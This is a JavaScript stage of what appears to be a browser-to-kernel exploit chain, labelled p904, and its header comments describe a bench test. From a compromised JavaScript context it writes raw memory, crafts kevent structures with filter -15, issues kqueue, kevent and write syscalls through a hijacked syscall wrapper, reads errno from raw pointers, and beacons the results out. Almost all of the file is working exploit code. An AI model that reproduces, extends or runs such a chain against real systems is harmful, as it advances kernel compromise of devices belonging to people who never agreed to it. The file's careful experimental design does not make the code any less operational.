// p904 -- can the kernel copyin from the chain's arena? (bench hex0x42424242, 2026-12-14)
//
// WHY: p903 (VERDICT 92/94) measured kevent EV_ADD of filter -15 returning EFAULT (14). The
// handler ran and failed to copy the changelist. Every syscall before this one only used the
// arena as a copyOUT destination (recvfrom wrote 456 bytes into it six times) or passed
// integers; kevent is the first that needs the kernel to copyIN a struct from it. The arena
// is the backing of a FontFace (boot.js: stage_raw becomes the font's ArrayBuffer), and
// nothing has ever shown the kernel can READ it. If it cannot, the EFAULT says nothing about
// filter -15, and no syscall that takes a struct from user memory can be driven from this
// chain with arena buffers. That would be a limit of the harness, and it would be cheap to
// know before building anything else on changelists, iovecs or sockaddr_in6s.
//
// THREE READINGS, ONE RUN, each followed by __error() so the errno is on the wire:
//   r1  kevent(kq, arena+0x00, 1, 0, 0, 0)       the 32-byte changelist at the arena start
//   r2  kevent(kq, arena+0x3e0, 1, 0, 0, 0)      the same 32 bytes at the end of a 0x400 buffer
//   r3  write(-1, arena+0x00, 32)                NEGATIVE CONTROL: a bad fd. The kernel checks
//                                                  the descriptor before the buffer, so this
//                                                  must be EBADF (9). If it comes back EFAULT,
//                                                  EFAULT is what this kernel answers for ANY
//                                                  arena pointer and reading 1/2 is void.
// The errno slot is one per thread: each reading is read in the round after its own call.
// Re-assignable globals only. The kevent calls are the p902 shape (process survived it 4x).
function ci_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 5;

  if (!globalThis.CI) {
    globalThis.CI = { KQUEUE: 0x16a, KEVENT: 0x16b, WRITE: 4, EV_ADD: 1, EV_ONESHOT: 0x10, kq: 0, res: [] };
    const K = globalThis.CI;
    K.buf = malloc(0x400);
    for (let i = 0; i < 0x400; i += 4) write32(K.buf + i, 0);
    // one kevent at the start, and an identical one at the end of the same buffer
    for (const off of [0x00, 0x3e0]) {
      write16(K.buf + off + 8, 0xfff1);          // filter -15
      write16(K.buf + off + 10, K.EV_ADD | K.EV_ONESHOT);
    }
  }
  const K = globalThis.CI;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 0 : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));
  const getpid = () => [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
  const call = (address, args) => ({ address: address, args: args });
  const sc = (id, args) => ({ rax: id, address: T.syscall_wrapper, args: args });
  const readErrnoAt = (ptr) => {
    if (typeof ptr !== 'bigint' || ptr === 0n) return 'no_pointer';
    try {
      const b = read_memory(Number(ptr), 4, 'ERRNO_CI');
      return String((b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0);
    } catch (e) { return 'read_failed'; }
  };

  let plan;
  if (r === 0) {
    plan = [sc(K.KQUEUE, [])];
  } else if (r === 1) {
    K.kq = s64(P[1]);
    beacon('CI_KQ', 'kqfd=' + K.kq + '|arena=0x' + K.buf.toString(16) + '|done=1');
    flush_beacons();
    if (!(K.kq > 0 && K.kq < 64)) {
      beacon('CI_SUM', 'kqfd=' + K.kq + '|verdict=kqueue_refused|done=1');
      flush_beacons();
      K.done = true;
      plan = getpid();
    } else {
      beacon('CI_CALL', 'op=kevent_start|kq=' + K.kq + '|ptr=arena+0x0|n=1');
      flush_beacons();
      plan = [sc(K.KEVENT, [K.kq, K.buf, 1, 0, 0, 0]), call(T.errno_fn, [])];
    }
  } else if (r === 2) {
    if (K.done) { plan = getpid(); }
    else {
    K.res.push({ tag: 'kevent_start', ret: s64(P[1]), errno: readErrnoAt(P[2]) });
    beacon('CI_R1', 'kevent_start=' + s64(P[1]) + '|errno=' + K.res[0].errno + '|done=1');
    flush_beacons();
    beacon('CI_CALL', 'op=kevent_end|kq=' + K.kq + '|ptr=arena+0x3e0|n=1');
    flush_beacons();
    plan = [sc(K.KEVENT, [K.kq, K.buf + 0x3e0, 1, 0, 0, 0]), call(T.errno_fn, [])];
    }
  } else if (r === 3) {
    if (K.done) { plan = getpid(); }
    else {
    K.res.push({ tag: 'kevent_end', ret: s64(P[1]), errno: readErrnoAt(P[2]) });
    beacon('CI_R2', 'kevent_end=' + s64(P[1]) + '|errno=' + K.res[1].errno + '|done=1');
    flush_beacons();
    beacon('CI_CALL', 'op=write_ctl|fd=-1|ptr=arena+0x0|n=32');
    flush_beacons();
    plan = [sc(K.WRITE, [-1, K.buf, 32]), call(T.errno_fn, [])];
    }
  } else {
    if (K.done) { plan = getpid(); }
    else {
    K.res.push({ tag: 'write_ctl', ret: s64(P[1]), errno: readErrnoAt(P[2]) });
    const a = K.res[0].errno, b = K.res[1].errno, c = K.res[2].errno;
    // the negative control decides whether the two kevent readings mean anything
    const ctlOk = (c === '9');
    let verdict;
    if (!ctlOk) verdict = 'VOID_control_not_EBADF';
    else if (a === '14' && b === '14') verdict = 'ARENA_NOT_COPYIN';
    else if (a === '14' || b === '14') verdict = 'OFFSET_DEPENDENT';
    else verdict = 'ARENA_COPYIN_OK_Keven_EFAULT_was_struct';
    beacon('CI_SUM', 'kqfd=' + K.kq +
      '|kevent_start=' + K.res[0].ret + '|errno_start=' + a +
      '|kevent_end=' + K.res[1].ret + '|errno_end=' + b +
      '|write_ctl=' + K.res[2].ret + '|errno_ctl=' + c + '|ctl_ok=' + (ctlOk ? 1 : 0) +
      '|verdict=' + verdict + '|alive=1|done=1');
    flush_beacons();
    plan = getpid();
    }
  }

  globalThis.POC_TAGS = ['call0', 'call1'];
  return plan;
}

function ci_done() {
  return (globalThis.POC_ROUND || 0) >= 4;
}

var poc_run = ci_run;
var poc_done = ci_done;
